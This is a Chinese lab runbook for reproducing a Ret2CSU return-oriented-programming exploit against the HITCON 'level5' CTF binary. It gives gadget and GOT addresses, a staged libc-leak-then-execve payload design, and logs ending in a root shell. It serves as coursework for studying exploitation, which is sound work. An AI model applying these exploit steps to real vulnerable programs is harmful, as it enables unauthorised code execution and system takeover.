# RUNBOOK：Ret2CSU（HITCON level5）复现步骤与实测摘要

> 本文件说明如何从零复现本组材料中的全部实验证据。所有命令实际执行于
> WSL2 Ubuntu 22.04（glibc 2.35 / gcc 11.4 / gdb 12.1 / binutils 2.38 /
> Python 3.10.12 / pwntools 4.15.1），Windows 侧通过
> `wsl -d Ubuntu-22.04 -- bash -lc "..."` 执行。

## 0. 目录约定

- 工作目录：`F:\软件系统与安全\_exp2_work\2a_ret2csu`
  （WSL 内 `/mnt/f/软件系统与安全/_exp2_work/2a_ret2csu`）
- 本文件所在目录即工作目录；源码在 `src/`，证据日志在 `assets/`。
- 路径含中文和空格，WSL 命令中务必加引号。

## 1. 环境要求

| 工具 | 本机实测版本 | 说明 |
| --- | --- | --- |
| WSL 发行版 | Ubuntu 22.04 | 需要 x86-64、可运行老 ELF |
| glibc | 2.35-0ubuntu3.15 | level5 运行时实际加载的 libc |
| Python | 3.10.12 | |
| pwntools | 4.15.1 | 需能 `from pwn import *` |
| gdb | 12.1 | 仅 `tools/verify_gdb.sh` 需要 |
| binutils | 2.38 | objdump/readelf |
| gcc | 11.4.0 | 仅 `tools/rebuild_compare.sh` 需要 |
| LibcSearcher | **不需要**（本机未安装且离线不可靠） | exp 直接用宿主 libc 符号偏移 |

获取环境版本证据：`bash tools/env_report.sh`（或 `make env`），日志见
`assets/run_libc_env.log`。

## 2. 复现步骤（逐条命令 + 实测输出摘要）

### 步骤 1：检查题目二进制可运行（基线）

```bash
cd '/mnt/f/软件系统与安全/_exp2_work/2a_ret2csu/src'
bash tools/baseline.sh | tee ../assets/run_level5_baseline.log
```

实测摘要（`assets/run_level5_baseline.log`）：

```
$ ./level5 < /dev/null
Hello, World
[exit code: 0]
```

说明：二进制在本机 glibc 2.35 下可正常启动；stdin 关闭时 main 正常返回，退出码 0。

### 步骤 2：核实二进制保护机制与 gadget 真实地址

```bash
bash tools/verify_gadgets.sh | tee ../assets/run_binary_recon.log
```

实测摘要（`assets/run_binary_recon.log`）：

- `readelf -sW`：`__libc_csu_init` = `0x4005c0`，大小 101；
- `objdump`：`0x400600 mov rdx,r13` / `0x400603 mov rsi,r14` /
  `0x400606 mov edi,r15d` / `0x400609 call [r12+rbx*8]`；
  `0x40061a` 起为 `pop rbx/rbp/r12/r13/r14/r15; ret`（到 `0x400624`）；
- checksec：amd64、Partial RELRO、No canary、NX enabled、No PIE(0x400000)、未 strip；
- 关键符号：`main=0x400587`、`write@plt=0x400430`、`read@plt=0x400440`、
  `write@got=0x601018`、`read@got=0x601020`、`.bss=0x601040`。

### 步骤 3：gdb 断点观察 gadget 行为（可选但建议）

```bash
bash tools/verify_gdb.sh | tee ../assets/run_gdb_gadgets.log
```

实测摘要（`assets/run_gdb_gadgets.log`，第一阶段 payload，r15 故意设为
`0xdeadbeef00000001`）：

```
[0x40061a] pop 段入口: rsp=0x7fffffffdff0
[0x400600] call 段入口: rbx=0 rbp=0x1 r12=0x601018 r13=0x8 r14=0x601018 r15=0xdeadbeef00000001 rsp=0x7fffffffe028
[0x400609] 即将 call: rdx=0x8 rsi=0x601018 rdi=0x1        ← mov edi,r15d 清零高 32 位
[0x400614] cmp 之后: rbx=0x1 rbp=0x1 ZF=1                 ← jne 不跳，循环只执行一次
[0x400616] 收尾: rsp=0x7fffffffe028
[0x400624] ret 前: rsp=0x7fffffffe060, [rsp]=0x400587     ← 收尾共消耗 0x38，ret 到 main
```

说明：其中 `rsp` 是当次运行的具体值（栈地址受 ASLR 影响，每次重跑可能不同），但"`0x40061a→0x400600` 增加 0x38、调用返回后收尾再增加 0x38"的结论在多次运行中一致。

注意：正常启动时 `__libc_start_main` 也会执行一次 `__libc_csu_init`，脚本对断点
加了条件（`$r12 == 0x601018` 等）只观察 payload 那一次；否则日志里会出现两轮。

### 步骤 4：证伪常见错误写法地址（理解公开资料错在哪）

```bash
bash tools/probe_old_addresses.sh | tee ../assets/run_old_addr_crash.log
```

实测摘要（`assets/run_old_addr_crash.log`）：

- 官方二进制 `0x4005f0` 处字节为 `ff 48 85 ed 74 20…`，落在 `call _init` 指令
  中间；从 `0x4005f0` 反汇编得到 `dec DWORD PTR [rax-0x7b]; in eax,dx; …`；
- `0x400606` 实际是 `mov edi,r15d`，不是恢复寄存器的 gadget；
- 按常见错误写法布局发 payload：进程 **SIGSEGV（退出码 -11）**，收不到泄露；
- 常见错误写法 `from LibcSearcher import *` 在本机直接运行报
  `ModuleNotFoundError: No module named 'LibcSearcher'`；
- 官方脚本的 `0x400600/0x40061A` 与真实二进制一致。

### 步骤 5：本机重建 level5 对比（说明 glibc 2.34+ 已无该符号）

```bash
bash tools/rebuild_compare.sh | tee ../assets/run_rebuild_compare.log
```

实测摘要：gcc 11.4 / glibc 2.35 重建的 level5 中 `nm` 查不到
`__libc_csu_init` / `__libc_csu_fini`；而官方二进制中
`__libc_csu_init=0x4005c0`、`__libc_csu_fini=0x400630`。

### 步骤 6：运行完整利用（核心）

```bash
bash run.sh                     # 单次，日志 -> ../assets/run_exp.log
bash run.sh --repeat 3          # 连续 3 次，日志 -> ../assets/run_exp_repeat3.log
```

实测摘要（`assets/run_exp.log`，PID 4304）：

```
[+] [阶段 1] 泄露 write 地址 = 0x71b3f43149c0
[+] [阶段 1] 计算 libc 基址 = 0x71b3f4200000 (write 偏移 0x1149c0)
[*] [验证] /proc/4304/maps 中 libc 真实映射基址 = 0x71b3f4200000
[*] [验证] 计算基址与实际基址 一致 (差 0x0)
[+] [阶段 1] execve 地址 = 0x71b3f42eb040 (偏移 0xeb040)
[+] [阶段 2] 已向 bss(0x601040) 写入: execve=0x71b3f42eb040 + "/bin/sh\x00"
[*] [阶段 3] 已触发 execve("/bin/sh", NULL, NULL)
---------------- shell 输出开始 ----------------
uid=0(root) gid=0(root) groups=0(root)
PWNED_MARKER_2A
---------------- shell 输出结束 ----------------
[+] [结果] 成功拿到 shell, 泄露 write=0x71b3f43149c0, libc_base=0x71b3f4200000, execve=0x71b3f42eb040
[+] 全部完成
```

连续 3 次实测（`assets/run_exp_repeat3.log`）：**成功 3 / 3**，三次泄露分别是
`0x7eceac3149c0` / `0x780652d149c0` / `0x7df3605149c0`，对应 libc 基址
`0x7eceac200000` / `0x780652c00000` / `0x7df360400000`，均与 `/proc/maps` 一致。

## 3. 遇到的问题与解决

| 问题 | 现象 | 解决 |
| --- | --- | --- |
| 常见错误写法地址不匹配 | 用 `0x4005F0/0x400606` 发 payload → SIGSEGV | 以真实二进制 objdump 为准，改用 `0x400600/0x40061a`；旧地址实测证伪 |
| LibcSearcher 不可用 | `ModuleNotFoundError: No module named 'LibcSearcher'` | 直接读宿主 libc 的 `write/execve` 符号偏移，并用 `/proc/pid/maps` 校验基址 |
| 包内 libc 与宿主 libc 不同版本 | 包内 2.23（write=0xf7280），宿主 2.35（write=0x1149c0） | 按进程实际加载的 libc 计算；2.23 偏移只做参考 |
| pwntools 中文路径 | `BytesWarning: Text is not bytes` | `process(os.fsencode(BIN))` 传 bytes |
| gdb 断点命中正常启动流程 | 日志出现两轮寄存器输出 | 断点加条件（`$r12==0x601018`、`*(u64*)($rsp+0x10)==0x601018` 等），只观察 payload |
| 交互同步 | 固定 `sleep` 有竞态风险 | 利用 main 的 `Hello, World` 输出，用 `recvuntil` 精确同步 |
| bss 只有 8 字节声明 | 直接看 `.bss` size 不够放 16 字节 | 实际所在 RW LOAD 段按页映射（`0x601000–0x601fff` 可写），实测写入成功 |

## 4. 一键执行全部证据（可选）

```bash
cd '/mnt/f/软件系统与安全/_exp2_work/2a_ret2csu/src'
make baseline verify gdb old env rebuild run repeat
```

生成/刷新 `assets/` 下 8 个日志文件，对应报告图 1～图 8。
